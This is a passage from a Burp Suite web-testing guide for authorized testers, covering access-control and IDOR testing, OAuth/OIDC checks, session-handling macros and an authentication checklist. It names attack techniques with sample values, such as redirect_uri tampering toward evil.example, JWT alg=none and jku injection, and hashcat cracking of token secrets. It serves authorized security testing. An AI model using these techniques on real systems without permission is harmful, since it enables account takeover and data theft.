   - **Bypassed!** (red) — low-priv user got the admin response → broken access control.
   - **Enforced!** (green) — access denied as expected.
   - **Is enforced??? (please configure)** (yellow) — Autorize can't tell; configure the **enforcement detector** (a string/status that marks a denied response, e.g. `403`, "Access denied").
6. Configure **Enforcement Detector** and **Matching/Replace** rules for endpoints where the low-priv identity needs extra tweaks. Use **"intercept requests from repeater"** to feed specific requests.
7. Autorize also does an **unauthenticated** replay (no token) — catch endpoints missing auth entirely.

### Auth Analyzer (BApp Store)

Similar concept, strong for **multi-role matrices** and **IDOR parameter fuzzing** (it can auto-extract and re-inject CSRF tokens and per-user parameters).

1. Install from BApp Store. Open the **Auth Analyzer** tab.
2. Create a **Session** per role (e.g. "user-B", "unauth"), pasting each role's headers/cookies. Auth Analyzer can **auto-extract** dynamic values (CSRF tokens, IDs) from responses and re-insert them into subsequent requests — configure these under the session's **Parameters** (extract from response, replace in request).
3. Start the analyzer, then browse as the primary (high-priv) user. Each session replays and reports **SAME / DIFFERENT / ENFORCED** status per role.
4. Use it specifically for **IDOR**: mark an object identifier as a parameter and let it swap in user-B's ID, confirming whether user A can read/modify user B's objects.

### Manual IDOR / privilege-escalation in Repeater

When you want precision, do it by hand:

- Capture `GET /api/account/1005` as user A. In Repeater, swap the ID to user B's `1006`, keep user A's session, resend. Authenticated-but-unauthorized data returned = **IDOR** (A01).
- Test vertical escalation: hit admin endpoints (`/admin`, `/api/users`, `/api/users/{id}/role`) with a normal user's session.
- Test **forced browsing / missing function-level access control**: request admin-only pages directly by URL even if the UI hides the link.
- Test parameter-based role (`role=admin` in body, `?admin=true`) and header-based (`X-Role: admin`) trust.

**Academy:** https://portswigger.net/web-security/access-control and https://portswigger.net/web-security/access-control/idor

---

## OAuth 2.0 / OIDC Testing

Test both the **client** app and its handling of the **authorization server** responses. Watch the full flow in Proxy history: `/authorize` request, the redirect back with `code` (or `token` for implicit), and the `/token` / callback exchange.

### `redirect_uri` validation

- Tamper the `redirect_uri` on the `/authorize` request in Repeater: append a path (`.../callback/../evil`), swap host (`evil.example`), add a subdomain (`callback.evil.example`), use `@` tricks (`https://legit.com@evil.example`), add `?`/`#` fragments, try `localhost`, and test open-redirect chaining. If the auth server issues a `code`/token to an attacker-controlled `redirect_uri`, that is **authorization-code theft / account takeover**. Use **Burp Collaborator** as the malicious redirect target to catch the leaked code out-of-band.

### `state` / CSRF

- The `state` parameter is the OAuth CSRF defense on the callback. Test: remove `state`, reuse an old `state`, and check whether the callback accepts a response with a missing/mismatched `state`. No `state` validation → **login CSRF / forced account linking**. Also verify `nonce` handling for OIDC ID tokens (replay protection).

### Authorization-code interception & reuse

- Test whether an authorization `code` can be **replayed** (used twice) — it must be single-use.
- Check **PKCE**: for public clients, confirm `code_challenge`/`code_verifier` are enforced; a missing/ignored PKCE lets an intercepted code be redeemed by an attacker.
- Check whether a code issued for client A can be redeemed by client B, and whether the `redirect_uri` at the token step must exactly match the authorize step.

### Implicit-flow issues

- Implicit flow (`response_type=token`) returns the access token in the URL fragment — it leaks via `Referer`, history, and logs. Flag any use of implicit flow; recommend authorization-code + PKCE. Test whether tokens in the fragment are exposed to third-party scripts.

### Other OIDC/OAuth checks

- ID token (`id_token`) is a JWT — run the **JWT tests** above on it (`alg=none`, alg confusion, `jwk`/`jku`/`kid` injection, signature validation, `aud`/`iss`/`exp`).
- Scope escalation: request broader `scope` than the UI grants; test whether the token comes back with elevated scope.
- SSRF via `request_uri` / JWKS URL if the auth server fetches attacker-controlled URLs (use Collaborator) — the same primitive as the JWT `jku` attack above.

**Academy:** https://portswigger.net/web-security/oauth and https://portswigger.net/web-security/oauth/openid

---

## Session-Handling Rules & Macros

For any authenticated testing at scale (Scanner, Intruder, Repeater on token-protected endpoints), Burp must maintain a valid session and re-authenticate when it expires. This is done with **Session handling rules**, **macros**, and the **cookie jar** under `Settings > Sessions` (Professional; Community has the same UI but no Scanner to drive it).

### The cookie jar

- Burp keeps a **cookie jar** (`Settings > Sessions > Cookie Jar`) of cookies seen across tools. A session-handling rule action **"Use cookies from the cookie jar"** injects the current session cookie into outgoing requests, so Repeater/Intruder/Scanner stay logged in as the browser does. Choose which tools update the jar (Proxy is on by default; enable others as needed).

### Recording a login macro

A **macro** is a saved sequence of one or more requests Burp can replay (e.g. GET the login page to grab a CSRF token, then POST credentials).

1. `Settings > Sessions > Macros > Add`. Burp opens a **recorder** showing recent Proxy history.
2. Select the request(s) that perform login (often: `GET /login` to fetch a fresh CSRF token + `POST /login` with credentials). Click **OK**.
3. In the macro editor, click **Configure item** on the `POST /login` and use **"Add"/parameter handling** so the CSRF token grabbed from the prior `GET`'s response is passed into the `POST` (Burp offers *"Derive from prior response"* — pick the token parameter). This makes the macro self-contained even when CSRF tokens rotate.
4. **Test macro** to confirm it returns a logged-in response.

### Automatic re-login on session expiry

1. `Settings > Sessions > Session Handling Rules > Add`.
2. **Rule actions > Add > Check session is valid.** Configure how Burp detects a logged-out state (a login-redirect, a "Please log in" string, or a 401/403). Set **"If session is invalid, run a macro"** and select your **login macro**. Optionally **"After running the macro, update cookie jar."**
3. Add a second action **"Run a macro"** unconditionally if you always want a fresh login before each request, or rely on the validity check to re-login only when needed.
4. **Scope tab:** restrict the rule to the **URL scope** (in-scope only) and the **tools** it applies to (Scanner + Intruder + Repeater, typically not Proxy so your interactive browsing is untouched). Scoping prevents the login macro from firing on unrelated hosts and prevents infinite loops.

### Automatically handling anti-CSRF tokens

- Add a session-handling action **"Run a macro"** whose macro fetches a page containing the fresh CSRF token, and configure the rule to **update the corresponding parameter** in the actual request from the macro's response. Burp then transparently swaps in a valid token for every automated request — essential for scanning/fuzzing token-protected forms.
- Alternatively, in newer Burp, Scanner's **"Recorded login"** and application-login configuration handle CSRF token flow automatically when set up via the scan's Login settings.

### Scoping session-handling rules (why it matters)

- A rule with no scope applies to **every** request from the selected tools, which can leak your credentials to out-of-scope hosts, cause redundant logins, or create loops (a login macro that itself trips the validity check). Always constrain **URL scope** to your target and be deliberate about which **tools** the rule covers. Order matters: rules run top-to-bottom; put narrowly-scoped rules first.

**Academy / docs:** https://portswigger.net/burp/documentation/desktop/settings/sessions and https://portswigger.net/burp/documentation/desktop/settings/sessions/session-handling-rules

---

## End-to-End Checklist: Login / Registration / Account-Management App

> Run against in-scope hosts with authorization. Use dedicated test accounts (at least two normal users + one admin) so IDOR/privilege tests have real targets.

### Setup

- [ ] Target scope set; embedded browser or CA-trusted external browser proxying through Burp.
- [ ] Two low-priv accounts (A, B) + one admin account provisioned.
- [ ] Resource pool created with conservative rate limits; lockout-safe test plan agreed.
- [ ] Bambda filters/highlights configured for session-cookie and missing-CSRF-token triage (optional aid).

### Authentication (A07)

- [ ] Credentials only ever sent over HTTPS; no creds in URL/query.
- [ ] Login error messages generic and identical for bad-user vs bad-password (no enumeration) — verified via Intruder Grep-Match and timing.
- [ ] No enumeration via registration or password-reset responses.
- [ ] Account lockout / rate limiting enforced server-side; not resettable by interleaving valid logins; keyed on account not just IP; not bypassable via GraphQL alias/batching or a single-packet race.
- [ ] Brute force / credential stuffing (Cluster/Pitchfork) blocked before exhaustion.
- [ ] No auth-bypass via SQL/NoSQL injection or logic (if injection in scope).
- [ ] Default/weak credentials not present.

### Registration

- [ ] Duplicate-account handling correct (case/whitespace/normalization) and **atomic** (no duplicate account via parallel/single-packet race).
- [ ] Server-side password policy enforced (not client-only).
- [ ] No mass-assignment (`role`, `isAdmin`, `emailVerified` rejected).
- [ ] Email verification enforced before privileged use; verification token unguessable, single-use, account-bound; no verification bypass.

### Password reset / change

- [ ] Reset token high-entropy (Sequencer-verified), single-use (including under a simultaneous/single-packet race), time-limited, invalidated after use/new-request.
- [ ] No host-header / X-Forwarded-Host poisoning of reset links (Collaborator-confirmed).
- [ ] Token not leaked via Referer or logs.
- [ ] Reset/change binds token to user server-side (no userId/email parameter takeover).
- [ ] Change-password requires current password; password change invalidates other sessions.

### MFA / 2FA

- [ ] MFA enforced server-side (no skip-the-step / force-browse bypass).
- [ ] OTP rate-limited; attempt counter not resettable by re-requesting, not bypassable via GraphQL batching or single-packet race; OTP single-use and short-lived.
- [ ] Backup codes / remember-device tokens high-entropy, not reusable across accounts.

### Session management (A07/A02)

- [ ] Session cookie has `HttpOnly`, `Secure`, appropriate `SameSite`; scope not over-broad.
- [ ] Session ID high-entropy (Sequencer-verified), not predictable/structured.
- [ ] Session rotated on login (no fixation).
- [ ] Session invalidated server-side on logout, on timeout, and on password change.

### CORS (A01/A05)

- [ ] Authenticated data APIs do **not** reflect an arbitrary `Origin` into `Access-Control-Allow-Origin` while setting `Access-Control-Allow-Credentials: true`.
- [ ] Origin allowlist is exact-match (no suffix/prefix/`null`/subdomain bypass) — verified in Repeater and, where reflected, with a cross-origin PoC + Collaborator.

### CSRF (A01/A07)

- [ ] State-changing actions protected by anti-CSRF token; token enforced, per-session/per-request, bound to user, not reusable after logout.
- [ ] SameSite + token combination adequate; no state-changing GETs.
- [ ] CSRF PoC generator used to confirm exploitability of any gap.

### JWT (if used) (A02/A08)

- [ ] `alg=none` rejected; RS256→HS256 confusion rejected; `jwk` (embedded key) and `jku` (attacker JWKS URL) headers not trusted; signature always verified against a server-held key.
- [ ] HS256 secret strong (not crackable via hashcat 16500).
- [ ] `kid` not injectable; `exp`/`aud`/`iss` validated; claims not tamperable for priv-esc/IDOR.

### Access control (A01)

- [ ] Horizontal: user A cannot access user B's objects (IDOR) — Autorize/Auth Analyzer + manual Repeater.
- [ ] Vertical: normal user cannot reach admin endpoints/functions (forced browsing, param/header role trust).
- [ ] Unauthenticated replay denied on all protected endpoints.
- [ ] GraphQL auth mutations discovered via introspection/InQL are covered by the same access-control tests.

### OAuth / OIDC (if used) (A01/A07)

- [ ] `redirect_uri` strictly validated (no host/path/subdomain/@ bypass) — Collaborator-confirmed.
- [ ] `state` (and OIDC `nonce`) enforced; codes single-use; PKCE enforced for public clients.
- [ ] No implicit-flow token leakage; ID-token JWT validated (run JWT checks incl. `jwk`/`jku`).

### Reporting

- [ ] Each finding mapped to OWASP Top 10 + WSTG/ASVS ID, with the exact Repeater request/response, reproduction steps, and remediation.
- [ ] Evidence saved to the Burp project file; Scanner issues triaged (false positives removed).

---

## Quick Tool Reference for This Work

| Task | Tool | Path / shortcut |
|---|---|---|
| Replay/modify a single request | Repeater | `Ctrl+R` to send |
| Race conditions (register-once, reset-token, OTP) | Repeater group (single-packet) / Turbo Intruder | Tab group > **Send group (parallel)** |
| Enumeration / brute force / fuzzing | Intruder | `Ctrl+I` to send; Sniper/Cluster bomb |
| Token/session randomness | Sequencer | Right-click response > Send to Sequencer |
| Diff two responses | Comparer | Right-click > Send to Comparer |
| Decode/encode tokens | Decoder / Inspector | `Decoder` tab; Inspector panel |
| Triage history (session cookie / missing CSRF) | Bambdas | Filter/highlight **Bambda** mode |
| Access-control replay | Autorize / Auth Analyzer | BApp Store extensions |
| GraphQL schema / auth mutations | InQL | BApp Store; introspection + batching |
| JWT attacks (incl. `jwk`/`jku`) | JWT Editor | BApp Store; JWT tab in Repeater |
| CORS reflected-origin theft | Repeater + Collaborator | Add `Origin` header; PoC page |
| Out-of-band (host-header, SSRF, redirect, `jku`) | Collaborator | `Burp > Collaborator` (Pro) |
| CSRF exploit | Engagement tools | Right-click > Generate CSRF PoC (Pro) |
| Custom passive/active checks (weak token regex, missing HttpOnly) | BChecks | `Settings > Scanner > BChecks` (Pro) |
| Stay logged in during automation | Session handling rules + macros | `Settings > Sessions` |
| Automated auth findings | Scanner (Crawl + Audit) | `Dashboard > New scan` (Pro) |

**Primary documentation index:** https://portswigger.net/burp/documentation and the free labs at https://portswigger.net/web-security. For race-condition tooling see `07-automation-and-apis.md`; for BChecks/Bambdas/extension authoring see the scanner and extensions references.
